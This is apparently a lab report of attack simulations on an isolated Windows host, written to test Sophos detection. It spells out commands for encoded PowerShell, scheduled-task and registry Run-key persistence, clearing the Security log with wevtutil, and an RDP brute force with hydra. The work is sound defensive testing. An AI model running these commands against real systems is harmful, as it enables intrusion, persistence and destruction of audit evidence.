# Attack Simulation — Native Commands

> ⚠️ Lab only. Benign payloads (`calc.exe`, `Write-Host`). Snapshot taken before attacks.
> Windows commands ran in PowerShell as Administrator on `DESKTOP-TRF9U79`; Kali commands on 10.10.10.20.

---

## Attack 01 — Encoded PowerShell · T1059.001 / T1027.010

**What an attacker gets:** the real command is hidden in Base64, so a quick glance at the process list or the command line doesn't reveal intent.

```powershell
$cmd = 'Write-Host "LAB T1059.001 T1027.010 encoded ps executed"'
$b   = [Text.Encoding]::Unicode.GetBytes($cmd)
$e   = [Convert]::ToBase64String($b)
powershell.exe -NoProfile -EncodedCommand $e
```

| Part | Meaning |
|---|---|
| `[Text.Encoding]::Unicode.GetBytes()` | PowerShell expects UTF-16LE bytes |
| `ToBase64String` | Turns the bytes into Base64 text |
| `-NoProfile` | Skips the user profile script, as attackers often do to run quietly and fast |
| `-EncodedCommand` | Tells PowerShell to decode and run it |

Run window: **2026-12-02 21:59:42 → 22:01:48 EST** (`Get-Date` before and after). Output: `LAB T1059.001 T1027.010 encoded ps executed`. Sophos alert: **none**. Found by hunting.

![Attack 01](../screenshots/shot-03-attack01-encoded-ps-executed.png)

---

## Attack 02 — Scheduled task persistence · T1053.005

```cmd
schtasks /create /tn "LabUpdaterT1053" /tr "calc.exe" /sc onlogon /f
```

| Part | Meaning |
|---|---|
| `/tn LabUpdaterT1053` | Task name (an innocent-looking "updater") |
| `/tr calc.exe` | What runs (a stand-in for malware) |
| `/sc onlogon` | Runs every time a user logs on, so it survives reboot |
| `/f` | Force-create, overwriting any task with the same name |

Result: `SUCCESS: The scheduled task "LabUpdaterT1053" has successfully been created.` Sophos alert: **none**. Found by hunting.

![Attack 02](../screenshots/shot-06-attack02-schtask-created.png)

---

## Attack 03 — Registry Run key · T1547.001

```cmd
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabRunKeyT1547 /d calc.exe /f
```

| Part | Meaning |
|---|---|
| `HKCU\…\Run` | Programs listed here start at user logon |
| `/v LabRunKeyT1547` | Value name |
| `/d calc.exe` | Program to launch |
| `/f` | Force, with no prompt |

Sophos alert: **3 detections** (first at 2026-12-02 23:40:33): *Adding Entry to Registry Run Key*, *PowerShell Adds Registry Run Key Persistence*, *Registry Run Keys / Startup Folder – Adding Run Key via Reg*.

![Run key detection](../screenshots/shot-19b-detection-runkey.png)

---

## Attack 04 — Clear Windows Security log · T1685.005 (formerly T1070.001)

```cmd
wevtutil cl Security
```

| Part | Meaning |
|---|---|
| `wevtutil` | Built-in Windows Event Log utility |
| `cl Security` | Clears the Security log, which wipes logon and audit evidence |

Leaves **Event 1102** ("The audit log was cleared"). Sophos alert: **"Windows Security Event Log Cleared"** (2026-12-03 00:01:54).

![Attack 04](../screenshots/shot-10-attack04-clearlog.png)

---

## Attack 05 — RDP brute force · T1110.001

### 5a. Target preparation (Windows)
```cmd
net user labvictim P@ssw0rd123! /add
net localgroup "Remote Desktop Users" labvictim /add
```
> Throwaway lab account with a deliberately weak password, used only inside the isolated lab. It is removed in Cleanup below. Never reuse it.

Sophos alert: **5 detections** at 2026-12-03 19:14:18 (*Local User Account Creation Using Net.exe*, *Adding a Group or a User to a Group Using Net.exe*, *New User Added to Remote Desktop Users LocalGroup*).

![Account prep](../screenshots/shot-13-attack05-rdp-enabled.png)

### 5b. Reconnaissance (Kali)
```bash
nmap -Pn -p 3389 10.10.10.10
```
| Part | Meaning |
|---|---|
| `-Pn` | Skip host discovery (ICMP may be blocked) |
| `-p 3389` | Check only the RDP port |

### 5c. Capture (Kali)
Wireshark on **`eth1`** (internal adapter), filter `tcp.port == 3389`, analysed live. The capture wasn't saved to disk, so the evidence is the screenshot `shot-18`.

### 5d. Brute force (Kali)
```bash
echo -e 'password\n123456\nadmin\nWelcome1\nP@ssw0rd123!' > pw.txt
hydra -l labvictim -P pw.txt rdp://10.10.10.10
```
| Part | Meaning |
|---|---|
| `-l labvictim` | Single username |
| `echo -e … > pw.txt` | Builds a 5-entry wordlist of common passwords (one per line) |
| `-P pw.txt` | Use that wordlist |
| `rdp://10.10.10.10` | Protocol module + target |

Result: `[3389][rdp] host: 10.10.10.10 login: labvictim password: P@ssw0rd123!`. Hydra ran 21:46:23 → 21:46:27 EST, so the account was cracked in **4 seconds**. Across two runs the host logged **10 × Event 4625** from 10.10.10.20.

![Hydra](../screenshots/shot-17-hydra-rdp-cracked.png)

---

## Cleanup

```cmd
schtasks /delete /tn LabUpdaterT1053 /f
reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabRunKeyT1547 /f
net user labvictim /delete
```
Or restore the `01-sophos-baseline` snapshot.
